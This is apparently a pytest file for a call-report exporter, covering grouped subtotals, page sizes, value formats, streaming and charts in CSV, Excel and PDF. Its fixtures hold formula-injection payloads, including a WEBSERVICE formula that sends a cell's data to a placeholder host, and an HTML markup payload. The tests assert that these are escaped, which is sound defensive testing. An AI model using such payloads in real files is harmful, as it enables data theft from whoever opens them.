"""Project 5's exporters: group headings and subtotals, page setup, value formats and the line chart, on hand-built
results (the masked-output test needs build_custom and lives with Task 4)."""
import csv
import io
from datetime import date, datetime
from zoneinfo import ZoneInfo

from openpyxl import load_workbook
from pypdf import PdfReader
from reportlab.lib.pagesizes import A4, LETTER, landscape

from backend.schemas.report_builder import Formats, PageSetup
from backend.schemas.reports import Column, GroupBlock, LineChart, LinePoint, Table
from backend.services.reports import exporters
from backend.services.reports.exporters import (
    DATE_FORMATS,
    DURATION_FORMATS,
    cell_text,
    chart_scale,
    lines_to_table,
    table_lines,
    to_pdf,
    to_xlsx,
    truncated_note,
    write_csv,
    write_xlsx,
)
from tests.test_report_exporters import csv_rows, pdf_text, sample

EVIL = ['=1+1', '+cmd', '@SUM(A1)', '-2+3', '\x01x']
COLS = [Column(key="caller_name", label="=HYPERLINK(\"http://x\")", kind="text"),
        Column(key="duration_seconds", label="+Length", kind="duration"),
        Column(key="flagged", label="@Flags", kind="bool")]  # a Yes/No field, as the catalogue has it


def grouped(label='=WEBSERVICE("https://x/?"&C2)', page=None, formats=None):
    t = Table(key="calls", title="Calls", columns=COLS, total_rows=2, page=1, page_size=2,
              rows=[{"caller_name": e, "duration_seconds": 61, "flagged": i == 0} for i, e in enumerate(EVIL[:2])],
              groups=[GroupBlock(label=label, start=0, count=2, subtotal={
                  "caller_name": "Subtotal: 2 calls", "duration_seconds": 122, "flagged": 3})],
              total={"caller_name": "Total: 2 calls", "duration_seconds": 122, "flagged": 0})
    return sample(tables=[t]).model_copy(update={"key": "custom", "cards": [], "bars": None, "heatmap": None,
                                                  "page": page or PageSetup(), "formats": formats})


def test_builder_label_formula_escaped():
    rows = csv_rows(grouped())
    assert rows[0] == ["'=HYPERLINK(\"http://x\")", "'+Length", "'@Flags"]
    assert rows[1] == ['\'=WEBSERVICE("https://x/?"&C2)'] and rows[2][0] == "'=1+1"
    assert rows[4] == ["Subtotal: 2 calls", "2:02", "3"]  # numbers are not prefixed
    ws = load_workbook(io.BytesIO(to_xlsx(grouped()))).worksheets[0]
    cells = [c for row in ws.iter_rows() for c in row if c.value is not None]
    assert all(c.data_type != "f" for c in cells)
    assert ws["A2"].value == '=WEBSERVICE("https://x/?"&C2)' and ws["A2"].data_type == "s"
    assert ws["C5"].value == 3 and not isinstance(ws["C5"].value, bool)  # the subtotal count stays a number


def test_yes_no_columns_count_in_subtotals_and_totals():
    """Rows say Yes/No; a subtotal or total holds how many are Yes, and every format writes that number."""
    rows = csv_rows(grouped())
    assert [r[2] for r in rows[2:6]] == ["Yes", "No", "3", "0"]
    ws = load_workbook(io.BytesIO(to_xlsx(grouped()))).worksheets[0]
    assert [ws[f"C{r}"].value for r in range(3, 7)] == ["Yes", "No", 3, 0]
    assert all(type(ws[f"C{r}"].value) is int for r in (5, 6))
    text = " ".join(pdf_text(to_pdf(grouped())).split())  # PDF readers differ on spaces vs line breaks
    assert "Subtotal: 2 calls 2:02 3 " in text and "Total: 2 calls 2:02 0 " in text
    assert "Yes" in text and "No" in text
    zone = ZoneInfo("UTC")
    assert cell_text(COLS[2], True, zone, summary=True) == "Yes"  # a real True/False stays Yes/No
    assert cell_text(COLS[2], 3, zone) == "Yes"  # outside a summary row, unchanged


def test_excel_headings_subtotals_and_totals_are_bold():
    ws = load_workbook(io.BytesIO(to_xlsx(grouped()))).worksheets[0]
    assert ws["A2"].font.b and ws["B2"].value is None  # a heading is one cell
    assert not ws["A3"].font.b and ws["A5"].font.b and ws["A6"].font.b
    assert ws["A6"].value == "Total: 2 calls"


def test_group_heading_markup_is_escaped_in_the_pdf():
    text = pdf_text(to_pdf(grouped(label='<a href="//evil">x</a><font size=40>')))
    assert '<a href="//evil">x</a><font size=40>' in text


def test_pdf_prints_long_arabic_and_emoji_labels():
    label = "مكالمات العملاء الجدد " * 2 + "📞"
    to_pdf(grouped(label=label[:60]))  # draws without raising


def test_pdf_page_size_and_orientation():
    for page, size in ((PageSetup(), landscape(A4)), (PageSetup(orientation="portrait", paper="letter"), LETTER),
                       (PageSetup(orientation="landscape", paper="letter"), landscape(LETTER))):
        box = PdfReader(io.BytesIO(to_pdf(grouped(page=page)))).pages[0].mediabox
        assert (round(float(box.width)), round(float(box.height))) == tuple(round(x) for x in size)


def test_formats_map_to_fixed_pairs():
    zone = ZoneInfo("UTC")
    at = datetime(2026, 11, 24, 9, 5)
    col = Column(key="t", label="T", kind="datetime")
    dur = Column(key="d", label="D", kind="duration")
    assert [cell_text(col, at, zone, Formats(date=f, duration="m:ss")) for f in DATE_FORMATS] == [
        "24 Nov 2026 09:05", "24/11/2026 09:05", "2026-11-24 09:05"]
    assert [cell_text(dur, 222, zone, Formats(date="yyyy-mm-dd", duration=f)) for f in DURATION_FORMATS] == [
        "3:42", "0:03:42", "222"]
    assert cell_text(col, at, zone) == "2026-11-24 09:05"  # a ready-made report's downloads are unchanged
    wb = load_workbook(io.BytesIO(to_xlsx(grouped(formats=Formats(date="dd/mm/yyyy", duration="seconds")))))
    assert wb.worksheets[0]["B3"].value == 61 and wb.worksheets[0]["B3"].number_format == "0"
    allowed = {fmt for _, fmt in DATE_FORMATS.values()} | {"m:ss", "[h]:mm:ss", "0", "General"}
    assert {c.number_format for row in wb.worksheets[0].iter_rows() for c in row} <= \
        allowed | {f"{fmt} hh:mm" for _, fmt in DATE_FORMATS.values()}


def test_format_rules_in_detail():
    zone = ZoneInfo("UTC")
    dur = Column(key="d", label="D", kind="duration")
    hms = Formats(date="d mmm yyyy", duration="h:mm:ss")
    assert [cell_text(dur, s, zone, hms) for s in (0, 3725, None)] == ["0:00:00", "1:02:05", "—"]
    assert cell_text(dur, 3725, zone, Formats(date="d mmm yyyy", duration="m:ss")) == "1:02:05"  # today's rule
    assert DATE_FORMATS["d mmm yyyy"][0](date(2026, 3, 5)) == "5 Mar 2026"  # no leading zero
    assert [DURATION_FORMATS["m:ss"][1](s) for s in (59, 3600)] == ["m:ss", "[h]:mm:ss"]
    assert DURATION_FORMATS["h:mm:ss"][1](5) == "[h]:mm:ss" and DURATION_FORMATS["seconds"][1](5) == "0"
    col = Column(key="t", label="T", kind="datetime")
    out = io.BytesIO()
    result = grouped(formats=Formats(date="d mmm yyyy", duration="h:mm:ss"))
    t = result.tables[0].model_copy(update={"columns": [*COLS, col],
                                            "rows": [{**r, "t": datetime(2026, 11, 24, 9, 5)}
                                                     for r in result.tables[0].rows]})
    write_xlsx(result.model_copy(update={"tables": [t]}), out, None, 10)
    ws = load_workbook(out).worksheets[0]
    assert ws["B3"].number_format == "[h]:mm:ss" and ws["D3"].number_format == "d mmm yyyy hh:mm"


def test_a_streamed_grouped_table_keeps_headings_and_subtotals():
    result = grouped()
    head = result.model_copy(update={"tables": [result.tables[0].model_copy(update={"rows": [], "groups": []})]})
    t = result.tables[0]
    chunks = [[("heading", t.groups[0].label), t.rows[0]], [t.rows[1], ("subtotal", t.groups[0].subtotal)]]
    out = io.StringIO()
    write_csv(head, out, chunks, row_cap=5_000)
    assert [r[0] for r in csv.reader(io.StringIO(out.getvalue()))][1:] == [
        '\'=WEBSERVICE("https://x/?"&C2)', "'=1+1", "'+cmd", "Subtotal: 2 calls", "Total: 2 calls"]
    truncated = head.model_copy(update={"truncated": True})
    out = io.StringIO()
    write_csv(truncated, out, chunks, row_cap=5_000)
    last = list(csv.reader(io.StringIO(out.getvalue())))[-1]  # quoted in the file: "5,000" holds a comma
    assert last == [truncated_note(5_000)] and "5,000" in truncated_note(5_000)


def test_a_streamed_grouped_workbook_keeps_headings_and_measures_rows_only():
    result = grouped()
    head = result.model_copy(update={"tables": [result.tables[0].model_copy(update={"rows": [], "groups": []})]})
    t = result.tables[0]
    chunks = [[("heading", "A very long group heading that must not widen the first column at all"), t.rows[0]],
              [t.rows[1], ("subtotal", t.groups[0].subtotal)]]
    out = io.BytesIO()
    write_xlsx(head, out, chunks, row_cap=5_000)
    ws = load_workbook(out).worksheets[0]
    assert [ws.cell(r, 1).value for r in range(1, 7)] == [
        '=HYPERLINK("http://x")', "A very long group heading that must not widen the first column at all", "=1+1",
        "+cmd", "Subtotal: 2 calls", "Total: 2 calls"]
    assert ws.column_dimensions["A"].width < 40


def test_table_lines_without_chunks_walks_the_blocks():
    t = grouped().tables[0]
    extra = {"caller_name": "outside", "duration_seconds": 1, "flagged": False}
    t = t.model_copy(update={"rows": [*t.rows, extra]})
    assert [kind for kind, _ in table_lines(t)] == ["heading", "row", "row", "subtotal", "row", "total"]
    plain = t.model_copy(update={"groups": [], "total": None})
    assert [kind for kind, _ in table_lines(plain)] == ["row"] * 3
    assert list(table_lines(plain, [[extra], [extra]])) == [("row", extra), ("row", extra)]  # Call detail's streams


def test_lines_to_table_rebuilds_rows_and_groups():
    t = grouped().tables[0]
    head = t.model_copy(update={"rows": [], "groups": []})
    loose = {"caller_name": "loose", "duration_seconds": 5, "flagged": False}
    chunks = [[loose, ("heading", t.groups[0].label), t.rows[0]], [t.rows[1], ("subtotal", t.groups[0].subtotal)],
              [("heading", "Sales"), loose]]
    rebuilt = lines_to_table(head, chunks)
    assert rebuilt.rows == [loose, t.rows[0], t.rows[1], loose] and rebuilt.total == t.total
    assert [(g.label, g.start, g.count, g.subtotal) for g in rebuilt.groups] == [
        (t.groups[0].label, 1, 2, t.groups[0].subtotal), ("Sales", 3, 1, None)]
    assert list(table_lines(rebuilt)) == [("row", loose), *list(table_lines(t))[:4], ("heading", "Sales"),
                                          ("row", loose), ("total", t.total)]


def test_a_background_pdf_of_a_grouped_table_with_its_chart():
    """What render_in does for a PDF: the streamed head (no rows, no groups, but its chart) plus the stream."""
    result = grouped().model_copy(update={"line": LineChart(title="Calls by day", points=[
        LinePoint(label=f"{d} Nov 2026", value=d % 4) for d in range(1, 31)])})
    t = result.tables[0]
    head = t.model_copy(update={"rows": [], "groups": []})
    chunks = [[("heading", "Billing"), *t.rows, ("subtotal", t.groups[0].subtotal)]]
    text = pdf_text(to_pdf(result.model_copy(update={"tables": [lines_to_table(head, chunks)]}), 5_000))
    assert "Calls by day" in text and "Billing" in text and "Subtotal: 2 calls" in text and "Total: 2 calls" in text
    assert "1 Nov 2026" in text and "30 Nov 2026" in text  # the first and last x labels


def test_line_chart_scale_and_labels():
    assert chart_scale(50) == (50, [0, 10, 20, 30, 40, 50])
    assert chart_scale(3) == (3, [0, 1, 2, 3])
    assert chart_scale(0) == (2, [0, 1, 2])
    assert chart_scale(7) == (8, [0, 2, 4, 6, 8])
    assert exporters.x_label_points(31) == [0, 3, 5, 8, 11, 14, 16, 19, 22, 25, 27, 30]
    assert exporters.x_label_points(5) == [0, 1, 2, 3, 4] and exporters.x_label_points(1) == [0]
    one = grouped().model_copy(update={"line": LineChart(title="Calls by hour",
                                                         points=[LinePoint(label="09:00", value=4)])})
    assert "Calls by hour" in pdf_text(to_pdf(one))
    empty = grouped().model_copy(update={"line": LineChart(title="Nothing", points=[])})
    assert "Nothing" not in pdf_text(to_pdf(empty))


def test_the_line_chart_stays_inside_its_drawing():
    exporters._register()
    points = [LinePoint(label=f"Week of {d} November 2026, a long label", value=d * 37) for d in range(40)]
    d = exporters._line(LineChart(title="Calls by week", points=points), 500)
    x0, y0, x1, y1 = d.getBounds()
    assert x0 >= 0 and y0 >= 0 and x1 <= d.width + 0.5 and y1 <= d.height + 0.5
    texts = [s.text for s in d.contents if hasattr(s, "text")]
    assert "1,500" in texts  # 39 × 37 = 1,443: the axis tops out at the next 1-2-5 step, with separators


def test_pdf_row_cap_clips_the_groups_and_keeps_the_total(monkeypatch):
    monkeypatch.setattr(exporters, "PDF_ROW_LIMIT", 3)
    rows = [{"caller_name": f"r{i}", "duration_seconds": 1, "flagged": False} for i in range(5)]
    t = grouped().tables[0].model_copy(update={"rows": rows, "groups": [
        GroupBlock(label="First", start=0, count=2, subtotal={"caller_name": "Sub one"}),
        GroupBlock(label="Second", start=2, count=2, subtotal={"caller_name": "Sub two"}),
        GroupBlock(label="Third", start=4, count=1, subtotal={"caller_name": "Sub three"})]})
    text = pdf_text(to_pdf(grouped().model_copy(update={"tables": [t]})))
    assert "Sub one" in text and "r2" in text and "Total: 2 calls" in text
    assert "r3" not in text and "Sub two" not in text and "Third" not in text and "Sub three" not in text
    assert "This PDF shows the first 3 rows" in text


def test_the_immediate_path_names_the_download_limit():
    result = grouped().model_copy(update={"truncated": True, "download_limit": 5_000})
    assert csv_rows(result)[-1] == [truncated_note(5_000)]
    ws = load_workbook(io.BytesIO(to_xlsx(result))).worksheets[0]
    assert ws.cell(ws.max_row, 1).value == truncated_note(5_000)
    assert "This download stops at 5,000 rows" in pdf_text(to_pdf(result))
    assert csv_rows(result.model_copy(update={"download_limit": None}))[-1] == [
        truncated_note(exporters.EXPORT_ROW_LIMIT)]


def test_sheet_names_never_come_from_labels():
    assert load_workbook(io.BytesIO(to_xlsx(grouped()))).sheetnames == ["Calls"]
